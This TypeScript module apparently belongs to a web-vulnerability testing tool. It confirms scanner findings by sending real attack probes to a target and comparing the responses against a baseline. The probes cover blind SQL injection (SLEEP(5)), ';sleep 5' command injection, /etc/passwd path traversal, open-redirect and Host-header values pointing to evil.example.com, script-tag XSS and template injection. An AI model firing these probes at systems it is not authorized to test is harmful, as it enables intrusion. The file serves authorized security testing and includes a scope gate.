/**
 * Verification Oracle — turns an asserted capability into a recorded observation.
 *
 * The vuln scanner in cyber-labs.ts is *heuristic*: it fires when a body contains
 * a reflected string, when a status is 3xx, when a header is echoed. Those are
 * candidates, not findings. This module is the missing middle stage:
 *
 *     candidate (from scan)
 *        → baseline sample  (status, headers, body hash, length, elapsed)
 *        → payload probe    (same vector, injected)
 *        → deterministic oracle decides: did behaviour change in a way that
 *          ONLY the injection can explain?
 *        → VerificationRecord { request, response, delta, confidence, verdict }
 *
 * A record with `confirmed: false` is as valuable as a confirmed one: it is the
 * difference between "a generator emitted a cheat-sheet" and "an engagement found
 * nothing here". Exploit payloads are only ever emitted from confirmed records,
 * so an empty exploit panel on a clean target is the correct signal, not a bug.
 *
 * Every oracle is deterministic: no LLM, no scoring model, no heuristics hidden
 * behind a threshold. Either `SLEEP(5)` cost five seconds or it did not.
 *
 * LEGAL: Authorized targets only. `isAllowed` is the scope gate; when supplied
 * and it returns false, the probe is never sent and the record is `blocked`.
 */

import { createHash } from "node:crypto";

// ── Records ────────────────────────────────────────────────────

export interface RequestRecord {
  method: string;
  url: string;
  body?: string;
  headers: Record<string, string>;
}

export interface ResponseRecord {
  status: number;
  headers: Record<string, string>;
  bodyLength: number;
  /** Short sha256 of the response body — stable fingerprint across runs. */
  bodyHash: string;
  /**
   * Truncated excerpt of the body, kept so a confirmed finding can quote what it
   * actually saw instead of describing a template. Never the whole document.
   */
  bodyPreview?: string;
  elapsedMs: number;
  atIso: string;
  error?: string;
}

export interface ProbeRecord {
  request: RequestRecord;
  response: ResponseRecord;
}

export interface VerificationDelta {
  statusChanged: boolean;
  hashChanged: boolean;
  lengthDelta: number;
  timingDeltaMs: number;
  /** 0..1 shingle similarity of the two bodies. 1 = identical text. */
  similarity: number;
}

export type VerificationConfidence = "none" | "low" | "medium" | "high";

export interface VerificationRecord {
  kind: string;
  label: string;
  confirmed: boolean;
  confidence: VerificationConfidence;
  /** Name of the deterministic check that decided this, e.g. "timing_delta". */
  oracle: string;
  /** One human-readable sentence with the actual numbers in it. */
  verdict: string;
  baseline: ProbeRecord;
  probe: ProbeRecord;
  delta: VerificationDelta;
  /** Extra samples used by timing oracles (median smoothing). */
  samples?: { baselineMs: number[]; probeMs: number[] };
  /** Set when the scope gate refused to send the probe. */
  blocked?: string;
}

export interface OracleOptions {
  /** Scope gate. Return false to refuse a probe; the record is then `blocked`. */
  isAllowed?: (url: string) => boolean | Promise<boolean>;
  timeoutMs?: number;
  /** Timing threshold for blind-injection oracles (ms). Default 4000. */
  timingThresholdMs?: number;
  /** Baseline/probe repetitions for timing oracles. Default 2. */
  timingSamples?: number;
}

/** Minimal transport so tests can inject a fake server without real sockets. */
export interface ProbeRunner {
  fetch: (
    method: string,
    url: string,
    headers?: Record<string, string>,
    body?: string,
    timeoutMs?: number,
  ) => Promise<{ status: number; headers: Record<string, string>; body: string; elapsedMs: number; error?: string }>;
}

// ── Primitives ────────────────────────────────────────────────

export function hashBody(body: string): string {
  return createHash("sha256").update(body, "utf8").digest("hex").slice(0, 16);
}

function tokenShingles(text: string, size = 4): Set<string> {
  const tokens = text.toLowerCase().split(/[^a-z0-9]+/).filter(Boolean);
  const out = new Set<string>();
  if (tokens.length < size) {
    if (tokens.length) out.add(tokens.join(" "));
    return out;
  }
  for (let i = 0; i <= tokens.length - size; i++) out.add(tokens.slice(i, i + size).join(" "));
  return out;
}

/** Jaccard similarity over 4-token shingles. 1 means the bodies read identically. */
export function bodySimilarity(a: string, b: string): number {
  if (a === b) return 1;
  const sa = tokenShingles(a);
  const sb = tokenShingles(b);
  if (!sa.size && !sb.size) return 1;
  if (!sa.size || !sb.size) return 0;
  let shared = 0;
  for (const s of sa) if (sb.has(s)) shared++;
  const union = sa.size + sb.size - shared;
  return union === 0 ? 1 : shared / union;
}

export function median(values: number[]): number {
  if (!values.length) return 0;
  const s = [...values].sort((x, y) => x - y);
  const mid = Math.floor(s.length / 2);
  if (s.length % 2) return s[mid] ?? 0;
  return Math.round(((s[mid - 1] ?? 0) + (s[mid] ?? 0)) / 2);
}

export function emptyResponse(error: string): ResponseRecord {
  return { status: 0, headers: {}, bodyLength: 0, bodyHash: hashBody(""), elapsedMs: 0, atIso: new Date().toISOString(), error };
}

function toResponse(
  r: { status: number; headers: Record<string, string>; body: string; elapsedMs: number; error?: string },
): ResponseRecord {
  return {
    status: r.status,
    headers: r.headers,
    bodyLength: r.body.length,
    bodyHash: hashBody(r.body),
    bodyPreview: r.body.length > 400 ? `${r.body.slice(0, 400)}…` : r.body,
    elapsedMs: r.elapsedMs,
    atIso: new Date().toISOString(),
    error: r.error,
  };
}

/** Default transport — real HTTP, manual redirects so 3xx stays observable. */
export function createHttpRunner(timeoutMs = 5000): ProbeRunner {
  return {
    async fetch(method, url, headers, body, perRequestTimeout) {
      const budget = perRequestTimeout ?? timeoutMs;
      const controller = new AbortController();
      const timer = setTimeout(() => controller.abort(), budget);
      const started = Date.now();
      try {
        const res = await fetch(url, { method, headers: headers ?? {}, body, redirect: "manual", signal: controller.signal });
        const text = await res.text().catch(() => "");
        const hdrs: Record<string, string> = {};
        res.headers.forEach((v, k) => { hdrs[k.toLowerCase()] = v; });
        return { status: res.status, headers: hdrs, body: text, elapsedMs: Date.now() - started };
      } catch (e) {
        return {
          status: 0, headers: {}, body: "",
          elapsedMs: Date.now() - started,
          error: e instanceof Error ? e.message : String(e),
        };
      } finally {
        clearTimeout(timer);
      }
    },
  };
}

interface RawProbe {
  body: string;
  record: ProbeRecord;
}

async function send(
  runner: ProbeRunner,
  method: string,
  url: string,
  headers?: Record<string, string>,
  body?: string,
  timeoutMs?: number,
): Promise<RawProbe> {
  // HTTP header names are case-insensitive; normalize before handing them to the
  // transport so `Origin` and `origin` behave identically for every oracle.
  const normalized: Record<string, string> = {};
  for (const [k, v] of Object.entries(headers ?? {})) normalized[k.toLowerCase()] = v;

  const res = await runner.fetch(method, url, normalized, body, timeoutMs);
  return {
    body: res.body,
    record: {
      request: { method, url, headers: normalized, body },
      response: toResponse(res),
    },
  };
}

function diff(baseline: RawProbe, probe: RawProbe, probeMs?: number): VerificationDelta {
  return {
    statusChanged: baseline.record.response.status !== probe.record.response.status,
    hashChanged: baseline.record.response.bodyHash !== probe.record.response.bodyHash,
    lengthDelta: probe.record.response.bodyLength - baseline.record.response.bodyLength,
    timingDeltaMs: probeMs !== undefined ? probeMs : probe.record.response.elapsedMs - baseline.record.response.elapsedMs,
    similarity: bodySimilarity(baseline.body, probe.body),
  };
}

// ── Oracles ───────────────────────────────────────────────────
//
// Each oracle returns a decision. The shape is deliberately the same for all of
// them so a new class of bug needs exactly one function, not a new pipeline.

export interface OracleOutcome {
  oracle: string;
  confirmed: boolean;
  confidence: VerificationConfidence;
  verdict: string;
  baseline: ProbeRecord;
  probe: ProbeRecord;
  delta: VerificationDelta;
  samples?: { baselineMs: number[]; probeMs: number[] };
}

interface OracleContext {
  url: string;
  runner: ProbeRunner;
  options: OracleOptions;
}

function originOf(u: string): string {
  try { return new URL(u).origin; } catch { return ""; }
}

/**
 * Blind injection, timing-decided. Real signature: the injected request costs
 * materially more wall-clock than a structurally identical control request, and
 * the *body* is otherwise unchanged (so it is not just an error page).
 */
async function oracleTiming(
  ctx: OracleContext,
  baselineUrl: string,
  payloadUrl: string,
  payloadLabel: string,
): Promise<OracleOutcome> {
  const threshold = ctx.options.timingThresholdMs ?? 4000;
  const rounds = Math.max(1, ctx.options.timingSamples ?? 2);

  const baselineMs: number[] = [];
  const probeMs: number[] = [];
  let baselineRaw: RawProbe | null = null;
  let probeRaw: RawProbe | null = null;

  for (let i = 0; i < rounds; i++) {
    const b = await send(ctx.runner, "GET", baselineUrl, undefined, undefined, ctx.options.timeoutMs);
    baselineRaw = baselineRaw ?? b;
    baselineMs.push(b.record.response.elapsedMs);
    const p = await send(ctx.runner, "GET", payloadUrl, undefined, undefined, (ctx.options.timeoutMs ?? 5000) + threshold);
    probeRaw = probeRaw ?? p;
    probeMs.push(p.record.response.elapsedMs);
  }

  const baseMed = median(baselineMs);
  const probeMed = median(probeMs);
  const deltaMs = probeMed - baseMed;
  const baseline = (baselineRaw as RawProbe).record;
  const probe = (probeRaw as RawProbe).record;
  const d = diff(baselineRaw as RawProbe, probeRaw as RawProbe, deltaMs);

  // Gate: the delay must be real, the response must still be a live response,
  // and the page must otherwise look like the baseline — a 30s timeout is not
  // evidence of SQLi, it is evidence of a timeout.
  const delayReal = deltaMs >= threshold;
  const serverAlive = probe.response.status > 0 && probe.response.status < 500;
  const sameShape = d.similarity >= 0.5 || !d.hashChanged;
  const confirmed = delayReal && serverAlive && sameShape;

  const why = confirmed
    ? `${payloadLabel}: control ${baseMed}ms vs payload ${probeMed}ms (+${deltaMs}ms) with ${(d.similarity * 100).toFixed(0)}% body overlap — delay is injection-caused.`
    : `No timing signal for ${payloadLabel}: control ${baseMed}ms vs payload ${probeMed}ms (+${deltaMs}ms), threshold ${threshold}ms — not confirmed.`;

  return {
    oracle: "timing_delta",
    confirmed,
    confidence: confirmed ? "high" : "none",
    verdict: why,
    baseline,
    probe,
    delta: d,
    samples: { baselineMs, probeMs },
  };
}

/** File-read, marker-decided. Only `/etc/passwd` structure counts as proof. */
async function oracleLfi(ctx: OracleContext, baseUrl: string): Promise<OracleOutcome> {
  const marker = /(^|\n)root:[^:\n]*:0:0:/;
  const baseline = await send(ctx.runner, "GET", baseUrl, undefined, undefined, ctx.options.timeoutMs);
  const payloads = [
    "/?file=../../../../../../etc/passwd",
    "/?page=../../../../../../etc/passwd",
    "/?path=....//....//....//etc/passwd",
    "/?view=../../../../../../etc/passwd",
  ];

  let best: RawProbe | null = null;
  for (const p of payloads) {
    const probe = await send(ctx.runner, "GET", baseUrl + p, undefined, undefined, ctx.options.timeoutMs);
    if (marker.test(probe.body)) { best = probe; break; }
    best = best ?? probe;
  }
  const probe = best as RawProbe;
  const d = diff(baseline, probe);
  const confirmed = marker.test(probe.body);

  return {
    oracle: "lfi_file_marker",
    confirmed,
    confidence: confirmed ? "high" : "none",
    verdict: confirmed
      ? `Path traversal read /etc/passwd: root entry present in ${probe.record.response.bodyLength} byte response (${probe.record.request.url}).`
      : `No /etc/passwd structure in any traversal response; largest delta ${d.lengthDelta} bytes — not confirmed.`,
    baseline: baseline.record,
    probe: probe.record,
    delta: d,
  };
}

/** Open redirect, Location-decided with an off-origin assertion. */
async function oracleRedirect(ctx: OracleContext, baseUrl: string): Promise<OracleOutcome> {
  const baseline = await send(ctx.runner, "GET", baseUrl, undefined, undefined, ctx.options.timeoutMs);
  const selfOrigin = originOf(baseUrl);
  const payloads = [
    "/?url=https://evil.example.com/fake-login",
    "/?next=https://evil.example.com/phishing",
    "//evil.example.com/%2f%2f",
    "/%5cevil.example.com",
    "/redirect?url=https://evil.example.com/",
  ];

  let offending: RawProbe | null = null;
  let last: RawProbe | null = null;
  for (const p of payloads) {
    const probe = await send(ctx.runner, "GET", baseUrl + p, undefined, undefined, ctx.options.timeoutMs);
    last = probe;
    const loc = probe.record.response.headers["location"] ?? "";
    const is3xx = probe.record.response.status >= 300 && probe.record.response.status < 400;
    if (is3xx && loc && originOf(loc) && originOf(loc) !== selfOrigin) { offending = probe; break; }
  }

  const probe = (offending ?? last) as RawProbe;
  const d = diff(baseline, probe);
  const loc = probe.record.response.headers["location"] ?? "";
  const confirmed = offending !== null;

  return {
    oracle: "redirect_off_origin",
    confirmed,
    confidence: confirmed ? "high" : "none",
    verdict: confirmed
      ? `${probe.record.response.status} with Location: ${loc} — redirects off-origin, confirmed.`
      : `No candidate produced an off-origin 3xx Location (last status ${probe.record.response.status}, location ${loc || "none"}) — not confirmed.`,
    baseline: baseline.record,
    probe: probe.record,
    delta: d,
  };
}

/** CORS, header-decided. Reflective ACAO alone is not enough: it needs credentials. */
async function oracleCors(ctx: OracleContext, baseUrl: string): Promise<OracleOutcome> {
  const origin = "https://evil.example.com";
  const baseline = await send(ctx.runner, "GET", baseUrl, undefined, undefined, ctx.options.timeoutMs);
  const probe = await send(
    ctx.runner,
    "GET",
    baseUrl,
    { Origin: origin, "Access-Control-Request-Method": "GET" },
    undefined,
    ctx.options.timeoutMs,
  );

  const acao = probe.record.response.headers["access-control-allow-origin"] ?? "";
  const acac = probe.record.response.headers["access-control-allow-credentials"] ?? "";
  const reflected = acao === origin || acao === "*";
  const credentials = acac.toLowerCase() === "true";

  // ACAO:* + credentials is rejected by browsers, so it is a config smell only.
  const confirmed = reflected && credentials;
  const confidence: VerificationConfidence = confirmed ? "high" : reflected ? "low" : "none";
  const d = diff(baseline, probe);

  return {
    oracle: "cors_reflect_with_credentials",
    confirmed,
    confidence,
    verdict: confirmed
      ? `Origin reflected (ACAO: ${acao}) with Allow-Credentials: true — cross-origin authenticated read is possible.`
      : reflected
        ? `Origin reflected (ACAO: ${acao}) but Allow-Credentials: ${acac || "absent"} — untrusted sites cannot read credentialed responses; not confirmed.`
        : `ACAO absent or fixed (${acao || "none"}) — not confirmed.`,
    baseline: baseline.record,
    probe: probe.record,
    delta: d,
  };
}

/** XSS, decoding-decided. Reflection is only a finding when it survives unescaped. */
async function oracleXss(ctx: OracleContext, baseUrl: string): Promise<OracleOutcome> {
  const payload = "<script>alert(1)</script>";
  const baseline = await send(ctx.runner, "GET", baseUrl, undefined, undefined, ctx.options.timeoutMs);
  const params = ["q", "s", "search", "query", "id", "page", "name", "term"];

  let hit: RawProbe | null = null;
  let last: RawProbe | null = null;
  for (const param of params) {
    const probe = await send(
      ctx.runner,
      "GET",
      `${baseUrl}/?${param}=${encodeURIComponent(payload)}`,
      undefined,
      undefined,
      ctx.options.timeoutMs,
    );
    last = probe;
    const rawReflection = probe.body.includes(payload);
    const escaped = probe.body.includes("&lt;script") || probe.body.includes("&#60;script") || probe.body.includes("\\u003cscript");
    if (rawReflection && !escaped) { hit = probe; break; }
  }

  const probe = (hit ?? last) as RawProbe;
  const d = diff(baseline, probe);
  const confirmed = hit !== null;

  return {
    oracle: "xss_unescaped_reflection",
    confirmed,
    // Reflected-but-unexecuted is still worth reporting, hence 'medium' ceiling.
    confidence: confirmed ? "medium" : "none",
    verdict: confirmed
      ? `Payload survived unescaped in the response body of ${probe.record.request.url} — executable in a text/html context, confirmed by reflection (execution not browser-verified).`
      : `Payload was escaped or absent in all tested parameters; not confirmed.`,
    baseline: baseline.record,
    probe: probe.record,
    delta: d,
  };
}

/** SSTI, arithmetic-decided: 7*7 must evaluate to 49 somewhere in the body. */
async function oracleSsti(ctx: OracleContext, baseUrl: string): Promise<OracleOutcome> {
  const baseline = await send(ctx.runner, "GET", baseUrl, undefined, undefined, ctx.options.timeoutMs);
  const param = "name";
  const control = await send(ctx.runner, "GET", `${baseUrl}/?${param}=7%2A7`, undefined, undefined, ctx.options.timeoutMs);
  const probe = await send(
    ctx.runner,
    "GET",
    `${baseUrl}/?${param}=${encodeURIComponent("{{7*7}}")}`,
    undefined,
    undefined,
    ctx.options.timeoutMs,
  );

  const baselineHad49 = /\b49\b/.test(baseline.body);
  const controlHas49 = /\b49\b/.test(control.body);
  const probeHas49 = /\b49\b/.test(probe.body);
  const confirmed = probeHas49 && !baselineHad49 && !controlHas49;
  const d = diff(baseline, probe, probe.record.response.elapsedMs - control.record.response.elapsedMs);

  return {
    oracle: "ssti_arithmetic_eval",
    confirmed,
    confidence: confirmed ? "high" : "none",
    verdict: confirmed
      ? "{{7*7}} evaluated to 49 where the literal 7*7 did not — template expression executed, confirmed."
      : `No arithmetic evaluation: control 49=${controlHas49}, payload 49=${probeHas49}, baseline 49=${baselineHad49} — not confirmed.`,
    baseline: control.record,
    probe: probe.record,
    delta: d,
  };
}

/** GraphQL, schema-decided. Introspection is only real when __schema comes back. */
async function oracleGraphql(ctx: OracleContext, baseUrl: string): Promise<OracleOutcome> {
  const q = JSON.stringify({ query: "{ __schema { queryType { name } types { name } } }" });
  const headers = { "Content-Type": "application/json", Origin: "https://evil.example.com" };
  const baseline = await send(ctx.runner, "GET", baseUrl, undefined, undefined, ctx.options.timeoutMs);

  let hit: RawProbe | null = null;
  let last: RawProbe | null = null;
  for (const path of ["/graphql", "/api/graphql", "/v1/graphql"]) {
    const probe = await send(ctx.runner, "POST", baseUrl + path, headers, q, ctx.options.timeoutMs);
    last = probe;
    if (probe.record.response.status === 200 && /"__schema"|"queryType"/.test(probe.body)) { hit = probe; break; }
  }

  const probe = (hit ?? last) as RawProbe;
  const d = diff(baseline, probe);
  const confirmed = hit !== null;

  return {
    oracle: "graphql_introspection_payload",
    confirmed,
    confidence: confirmed ? "high" : "none",
    verdict: confirmed
      ? `Introspection returned a schema graph at ${probe.record.request.url} (${probe.record.response.bodyLength} bytes).`
      : `No endpoint returned a __schema payload; not confirmed.`,
    baseline: baseline.record,
    probe: probe.record,
    delta: d,
  };
}

/** Host-header injection, echo-decided against a control host. */
async function oracleHostHeader(ctx: OracleContext, baseUrl: string): Promise<OracleOutcome> {
  const baseline = await send(ctx.runner, "GET", baseUrl, undefined, undefined, ctx.options.timeoutMs);
  const probe = await send(ctx.runner, "GET", baseUrl, { Host: "evil.example.com" }, undefined, ctx.options.timeoutMs);
  const echoed = probe.body.includes("evil.example.com") && !baseline.body.includes("evil.example.com");
  const d = diff(baseline, probe);

  return {
    oracle: "host_header_echo",
    confirmed: echoed,
    confidence: echoed ? "medium" : "none",
    verdict: echoed
      ? "Injected Host value was echoed into the response body — host-header poisoning path exists."
      : "Host value not echoed; not confirmed.",
    baseline: baseline.record,
    probe: probe.record,
    delta: d,
  };
}

// ── Registry ─────────────────────────────────────────────────

function oracleFor(kind: string, ctx: OracleContext, baseUrl: string): Promise<OracleOutcome> | null {
  switch (kind) {
    case "sqli":
      return oracleTiming(ctx, baseUrl, `${baseUrl}/?id=1'%20AND%20(SELECT%20*%20FROM%20(SELECT(SLEEP(5)))a)--`, "SLEEP(5) blind SQLi");
    case "cmdi":
      return oracleTiming(ctx, baseUrl, `${baseUrl}/?host=127.0.0.1%3Bsleep%205`, "command injection ;sleep 5");
    case "path_trav":
    case "lfi":
      return oracleLfi(ctx, baseUrl);
    case "open_redirect":
    case "redirect":
      return oracleRedirect(ctx, baseUrl);
    case "cors":
      return oracleCors(ctx, baseUrl);
    case "xss":
      return oracleXss(ctx, baseUrl);
    case "ssti":
      return oracleSsti(ctx, baseUrl);
    case "graphql":
      return oracleGraphql(ctx, baseUrl);
    case "host_header":
      return oracleHostHeader(ctx, baseUrl);
    default:
      return null;
  }
}

/** Kinds this module can decide deterministically today. */
export function supportedOracleKinds(): string[] {
  return ["sqli", "cmdi", "path_trav", "lfi", "open_redirect", "redirect", "cors", "xss", "ssti", "graphql", "host_header"];
}

// ── Public entry points ──────────────────────────────────────

export interface CandidateFinding {
  kind: string;
  label?: string;
  url?: string;
}

async function gate(url: string, options: OracleOptions): Promise<string | null> {
  if (!options.isAllowed) return null;
  const ok = await options.isAllowed(url);
  return ok ? null : "scope gate refused probe: target not in authorized allowlist";
}

/**
 * Verify one candidate finding. Never throws: a transport error becomes an
 * unconfirmed record so the report can distinguish "we tried and saw nothing"
 * from "we never tried".
 */
export async function confirmFinding(
  finding: CandidateFinding,
  fallbackBaseUrl: string,
  runner: ProbeRunner = createHttpRunner(),
  options: OracleOptions = {},
): Promise<VerificationRecord> {
  const label = finding.label || finding.kind;
  const baseUrl = originOf(finding.url || "") || originOf(fallbackBaseUrl) || fallbackBaseUrl;

  const blocked = await gate(baseUrl, options);
  if (blocked) {
    const none: ProbeRecord = {
      request: { method: "GET", url: baseUrl, headers: {} },
      response: emptyResponse("blocked by scope gate"),
    };
    return {
      kind: finding.kind,
      label,
      confirmed: false,
      confidence: "none",
      oracle: "scope_gate",
      verdict: blocked,
      baseline: none,
      probe: none,
      delta: { statusChanged: false, hashChanged: false, lengthDelta: 0, timingDeltaMs: 0, similarity: 1 },
      blocked,
    };
  }

  const ctx: OracleContext = { url: baseUrl, runner, options };
  const run = oracleFor(finding.kind, ctx, baseUrl);
  if (!run) {
    const none: ProbeRecord = {
      request: { method: "GET", url: baseUrl, headers: {} },
      response: emptyResponse("no oracle"),
    };
    return {
      kind: finding.kind,
      label,
      confirmed: false,
      confidence: "none",
      oracle: "unavailable",
      verdict: `No deterministic oracle exists for "${finding.kind}" — left unconfirmed rather than asserted.`,
      baseline: none,
      probe: none,
      delta: { statusChanged: false, hashChanged: false, lengthDelta: 0, timingDeltaMs: 0, similarity: 1 },
    };
  }

  try {
    const outcome = await run;
    return { kind: finding.kind, label, ...outcome };
  } catch (e) {
    const msg = e instanceof Error ? e.message : String(e);
    const none: ProbeRecord = {
      request: { method: "GET", url: baseUrl, headers: {} },
      response: emptyResponse(msg),
    };
    return {
      kind: finding.kind,
      label,
      confirmed: false,
      confidence: "none",
      oracle: "transport_error",
      verdict: `Probe failed before it could decide: ${msg}`,
      baseline: none,
      probe: none,
      delta: { statusChanged: false, hashChanged: false, lengthDelta: 0, timingDeltaMs: 0, similarity: 1 },
    };
  }
}

/**
 * Verify a batch sequentially (sequential on purpose: parallel timing probes
 * would contaminate each other's measurements).
 */
export async function confirmFindings(
  findings: CandidateFinding[],
  fallbackBaseUrl: string,
  runner: ProbeRunner = createHttpRunner(),
  options: OracleOptions = {},
): Promise<VerificationRecord[]> {
  const seen = new Set<string>();
  const out: VerificationRecord[] = [];
  for (const f of findings) {
    const key = `${f.kind}@${f.url || fallbackBaseUrl}`;
    if (seen.has(key)) continue;
    seen.add(key);
    out.push(await confirmFinding(f, fallbackBaseUrl, runner, options));
  }
  return out;
}

/** Compact table for the report, one line per candidate. */
export function formatVerificationTable(records: VerificationRecord[]): string {
  if (!records.length) return "_No candidates were verified in this run._";
  const rows = ["| Candidate | Oracle | Confirmed | Evidence |", "|---|---|---|---|"];
  for (const r of records) {
    const mark = r.confirmed ? `yes (${r.confidence})` : r.blocked ? "blocked" : "no";
    const evidence = r.verdict.replace(/\|/g, "\\|");
    rows.push(`| ${r.label || r.kind} | ${r.oracle} | ${mark} | ${evidence} |`);
  }
  return rows.join("\n");
}
